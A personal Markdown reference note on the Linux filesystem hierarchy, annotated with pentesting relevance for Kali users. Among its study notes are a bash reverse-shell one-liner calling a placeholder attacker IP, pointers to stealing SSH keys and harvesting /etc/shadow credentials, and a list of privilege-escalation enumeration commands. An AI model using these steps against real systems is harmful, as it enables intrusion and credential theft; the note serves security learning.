# Linux-file-system

# 🗂️ Linux Filesystem Hierarchy — Quick Reference Notes

> **Purpose:** Personal reference note for Linux/Kali filesystem structure.
---

## 📌 What is FHS?

**FHS = Filesystem Hierarchy Standard**

Everything starts from **`/`** (root) — single tree structure.

```
/
├── bin/
├── boot/
├── dev/
├── etc/
├── home/
├── lib/
├── media/
├── mnt/
├── opt/
├── proc/
├── root/
├── run/
├── sbin/
├── srv/
├── sys/
├── tmp/
├── usr/
└── var/
```

---

## 📂 Directory-by-Directory Breakdown

---

### `/` — Root Directory
- **The starting point of the entire filesystem.**
- All other directories branch from here.
- Only the `root` user has full write access here.
- **Analogy:** Similar to Windows' `C:\`, but everything starts here — no drive letters.

```bash
ls /        # list everything in the root directory
```

---

### `/bin` — Essential User Binaries
- **Basic commands** — functional even during system boot and in single-user mode.
- Symlink to `/usr/bin` on modern distros (Ubuntu/Kali).
- **Contains:** `ls`, `cp`, `mv`, `rm`, `cat`, `echo`, `bash`, `sh`, `grep`, `ping`

```bash
which ls        # /usr/bin/ls
ls -la /bin     # usually -> /usr/bin (symlink)
```

> 🔴 **Pentesting relevance:** `/bin/bash`, `/bin/sh` — shell spawning, SUID exploitation target.

---

### `/sbin` — System/Admin Binaries
- Commands for **system administration** — mostly require root/sudo.
- Symlink to `/usr/sbin` on modern distros.
- **Contains:** `iptables`, `ip`, `ifconfig`, `reboot`, `shutdown`, `fdisk`, `fsck`, `useradd`, `usermod`

```bash
which iptables   # /usr/sbin/iptables
sudo /sbin/reboot
```

> 🔴 **Pentesting relevance:** `iptables` rules bypass, reading network config during post-exploitation.

---

### `/etc` — Configuration Files
- **System-wide configuration** files — mostly plain text, editable.
- No binaries here, only config files.
- **Critical files:**

| File | Purpose |
|------|---------|
| `/etc/passwd` | User account info (UID, GID, home dir, shell) |
| `/etc/shadow` | Hashed passwords (root only readable) |
| `/etc/group` | Group definitions |
| `/etc/hosts` | Local DNS mapping |
| `/etc/hostname` | System hostname |
| `/etc/resolv.conf` | DNS server config |
| `/etc/fstab` | Filesystem mount points at boot |
| `/etc/crontab` | System-wide cron jobs |
| `/etc/ssh/sshd_config` | SSH server configuration |
| `/etc/sudoers` | Sudo permissions (edit with `visudo`) |
| `/etc/os-release` | OS version info |
| `/etc/apt/sources.list` | APT package repositories |
| `/etc/network/interfaces` | Network interface config |

```bash
cat /etc/passwd         # view user list
cat /etc/os-release     # OS version
cat /etc/hosts          # local DNS entries
```

> 🔴 **Pentesting relevance:** `/etc/passwd` & `/etc/shadow` — credential harvesting. `/etc/crontab` — privilege escalation via writable cron. `/etc/sudoers` — sudo misconfiguration check.

---

### `/home` — User Home Directories
- Each regular user has a personal directory: `/home/username/`
- **Contains:** Personal files, config dotfiles (`.bashrc`, `.ssh/`, `.bash_history`)

```bash
ls /home                    # list all users
cat /home/rasel/.bash_history
ls -la /home/rasel/.ssh/    # SSH keys!
```

> 🔴 **Pentesting relevance:** `.bash_history` — command history leak. `.ssh/id_rsa` — private key theft. `.env` files — hardcoded credentials.

---

### `/root` — Root User's Home
- Home directory of the `root` user — **not** `/home/root`, directly `/root`.
- Regular users cannot access this.

```bash
sudo ls /root
sudo cat /root/.bash_history
```

> 🔴 **Pentesting relevance:** During post-exploitation, checking `/root/.ssh/` and `/root/.bash_history` is a standard step.

---

### `/tmp` — Temporary Files
- **All users have write access** — usually wiped on reboot.
- Programs store temporary files here.
- **World-writable** directory.

```bash
ls /tmp
echo "test" > /tmp/test.txt
```

> 🔴 **Pentesting relevance:** Malicious scripts/payloads are often dropped here. `find /tmp -writable` — privilege escalation check. Many exploits use `/tmp` as a staging area.

---

### `/var` — Variable Data
- Data that **changes frequently** during system operation.
- **Important subdirs:**

| Path | Purpose |
|------|---------|
| `/var/log/` | System & application logs |
| `/var/log/auth.log` | Authentication logs (SSH logins, sudo) |
| `/var/log/syslog` | General system log |
| `/var/log/apache2/` | Apache web server logs |
| `/var/log/nginx/` | Nginx logs |
| `/var/www/` | Web server document root |
| `/var/mail/` | User mailboxes |
| `/var/cron/` | Cron job data |
| `/var/lib/` | Application state data |

```bash
tail -f /var/log/auth.log       # live auth monitoring
cat /var/log/apache2/access.log
ls /var/www/html/               # web files
```

> 🔴 **Pentesting relevance:** Log files — trace attacker activity or find credentials. `/var/www/` — web app source code, config files with DB credentials.

---

### `/proc` — Process Information (Virtual FS)
- **Virtual filesystem** — does not exist on disk; the kernel generates it in real-time.
- Exposes running processes and system information.
- **Important entries:**

| Path | Purpose |
|------|---------|
| `/proc/[PID]/` | Directory for each running process |
| `/proc/[PID]/cmdline` | Process command line arguments |
| `/proc/[PID]/environ` | Process environment variables |
| `/proc/[PID]/maps` | Memory mappings |
| `/proc/version` | Kernel version |
| `/proc/cpuinfo` | CPU information |
| `/proc/meminfo` | Memory stats |
| `/proc/net/tcp` | Active TCP connections |
| `/proc/net/arp` | ARP table |

```bash
cat /proc/version           # kernel version
cat /proc/cpuinfo
cat /proc/net/tcp           # open TCP connections (hex format)
ls /proc/1234/              # info for PID 1234
cat /proc/1234/environ      # environment variables!
```

> 🔴 **Pentesting relevance:** `/proc/[PID]/environ` — credentials in environment variables. `/proc/net/tcp` — internal network discovery. In LFI vulnerabilities, `/proc/self/environ` can lead to RCE.

---

### `/sys` — System/Kernel Information (Virtual FS)
- Another **virtual filesystem** — hardware & kernel subsystem info.
- Modern alternative to `/proc` for hardware information.

```bash
cat /sys/class/net/eth0/address     # MAC address
ls /sys/class/net/                  # network interfaces
```

---

### `/dev` — Device Files
- **Everything is a file** — hardware devices are represented as files here.
- **Important entries:**

| Device | Purpose |
|--------|---------|
| `/dev/sda`, `/dev/sdb` | Hard disks |
| `/dev/sda1`, `/dev/sda2` | Disk partitions |
| `/dev/null` | Null device — discards output |
| `/dev/zero` | Zero generator |
| `/dev/random` | Random data generator |
| `/dev/urandom` | Non-blocking random data |
| `/dev/tty` | Current terminal |
| `/dev/pts/0` | Pseudo-terminal (SSH session) |
| `/dev/stdin`, `/dev/stdout`, `/dev/stderr` | Standard I/O |

```bash
ls /dev/sd*             # disk devices
cat /dev/urandom | head # random bytes (hex garbage)
echo "hello" > /dev/null   # discard output (common in scripts)
```

> 🔴 **Pentesting relevance:** `/dev/tcp` — bash TCP shell without netcat: `bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1`

---

### `/usr` — User Programs & Data
- **Large directory** — installed programs, libraries, documentation.
- **Structure:**

| Path | Purpose |
|------|---------|
| `/usr/bin/` | Non-essential user commands |
| `/usr/sbin/` | Non-essential admin commands |
| `/usr/lib/` | Libraries for programs |
| `/usr/local/` | Locally installed software (manual install) |
| `/usr/local/bin/` | Manually installed user commands |
| `/usr/share/` | Architecture-independent data, docs |
| `/usr/share/doc/` | Package documentation |
| `/usr/include/` | C header files |

```bash
ls /usr/bin/ | grep python      # python binaries
ls /usr/local/bin/              # manually installed tools
```

> 🔴 **Pentesting relevance:** `/usr/local/bin/` — check custom scripts for SUID. On Kali, most tools are in `/usr/bin/` or `/usr/share/`.

---

### `/opt` — Optional/Third-party Software
- **Manually installed** large third-party applications.
- Used when bypassing the package manager for installation.
- **Common on Kali:** BurpSuite, custom tools are often placed in `/opt/`

```bash
ls /opt/
ls /opt/BurpSuiteCommunity/
```

> 🔴 **Pentesting relevance:** Custom vulnerable apps (HackTheBox setups, etc.) are often in `/opt/`. Check for misconfigured permissions: `find /opt -writable`

---

### `/lib` & `/lib64` — Shared Libraries
- Shared libraries (`.so` files) used by programs — similar to Windows DLLs.
- Symlink to `/usr/lib` on modern distros.
- **`/lib64`** — 64-bit libraries.

```bash
ls /lib/x86_64-linux-gnu/       # shared libs
ldd /bin/ls                     # libraries used by the ls binary
```

---

### `/boot` — Boot Files
- **Bootloader & kernel files.**

| File | Purpose |
|------|---------|
| `vmlinuz-*` | Compressed Linux kernel |
| `initrd.img-*` | Initial RAM disk |
| `grub/grub.cfg` | GRUB bootloader config |

```bash
ls /boot/
cat /boot/grub/grub.cfg     # bootloader config
uname -r                    # currently running kernel version
```

---

### `/media` — Removable Media Mount Points
- USB drives, CD/DVDs are automatically mounted here.

```bash
ls /media/
ls /media/usb/
```

---

### `/mnt` — Manual Mount Points
- Admin manually mounts temporary filesystems here.

```bash
sudo mount /dev/sdb1 /mnt/
ls /mnt/
sudo umount /mnt/
```

---

### `/run` — Runtime Data
- Runtime data after system boot — PIDs, sockets, locks.
- Fresh on every reboot.

```bash
ls /run/
cat /run/sshd.pid       # SSH daemon PID
```

---

### `/srv` — Service Data
- Data for web servers, FTP servers is stored here.
- Alternative to `/var/www/` (convention varies by distro).

---

## 🔑 Kali Linux — Pentesting-Specific Important Paths

```
/usr/share/wordlists/           # rockyou.txt, dirb, dirbuster wordlists
/usr/share/metasploit-framework/# Metasploit modules
/usr/share/nmap/                # Nmap scripts (NSE)
/usr/share/exploitdb/           # searchsploit database
/usr/share/webshells/           # web shells (php, asp, jsp)
/usr/share/doc/                 # tool documentation
/usr/bin/msfconsole             # Metasploit
/usr/bin/nmap                   # Nmap
/usr/bin/burpsuite              # BurpSuite (if installed via apt)
/opt/                           # manually installed tools (BurpSuite Pro, etc.)
```

```bash
# Useful one-liners
ls /usr/share/wordlists/                        # available wordlists
gunzip /usr/share/wordlists/rockyou.txt.gz      # unzip rockyou
ls /usr/share/nmap/scripts/ | grep http         # HTTP nmap scripts
searchsploit apache 2.4                         # search exploits
```

---

## 🔐 Privilege Escalation — Key Filesystem Checks

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# World-writable files
find / -writable -type f 2>/dev/null | grep -v proc

# World-writable directories
find / -writable -type d 2>/dev/null

# Capabilities check
getcap -r / 2>/dev/null

# Cron jobs
crontab -l
cat /etc/crontab
ls /etc/cron.d/
ls /etc/cron.daily/

# Is shadow file readable?
ls -la /etc/shadow

# Config files with passwords
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /var/www/ 2>/dev/null
```

---

## ⚡ Quick File Permission Reference

```
rwxrwxrwx
│││││││││
│││││││└┘── Others (o)
│││││└┘──── Group (g)
│││└┘─────── Owner/User (u)
│
└─ File type: - (file), d (dir), l (symlink), b (block dev), c (char dev)

Permission bits:
r = 4 (read)
w = 2 (write)
x = 1 (execute)

Examples:
-rwxr-xr-x = 755 (owner: rwx, group: r-x, others: r-x)
-rw-r--r-- = 644 (owner: rw-, group: r--, others: r--)
-rwsr-xr-x = SUID set (s instead of x for owner)
```

```bash
stat /etc/passwd            # detailed file info
ls -la /etc/shadow          # permission check
chmod 755 script.sh         # set permissions
chown root:root file        # change ownership
```

---

## 🧠 Memory Aid — Key Associations

| If you need... | Go to... |
|----------------|----------|
| User credentials | `/etc/passwd`, `/etc/shadow` |
| Network config | `/etc/network/interfaces`, `/etc/hosts`, `/etc/resolv.conf` |
| SSH config | `/etc/ssh/sshd_config` |
| Web files | `/var/www/html/` |
| Logs | `/var/log/` |
| Cron jobs | `/etc/crontab`, `/var/spool/cron/` |
| Installed tools | `/usr/bin/`, `/usr/sbin/`, `/opt/` |
| Temp staging | `/tmp/`, `/dev/shm/` |
| Wordlists (Kali) | `/usr/share/wordlists/` |
| Kernel info | `/proc/version`, `uname -r` |
| SUID binaries | `find / -perm -4000` |
| Environment vars | `/proc/[PID]/environ` |

---

## 📝 Notes

- `/dev/shm` — shared memory, **world-writable**, often used as an alternative to `/tmp` for payload staging (not always logged)
- `df -h` — check disk usage
- `lsblk` — list block devices
- `mount` — view current mount points
- `findmnt` — view mount points in tree format

---

*Reference: Linux FHS 3.0 | Kali Linux Documentation*
*GitHub: [raselhossain79](https://github.com/raselhossain79)*
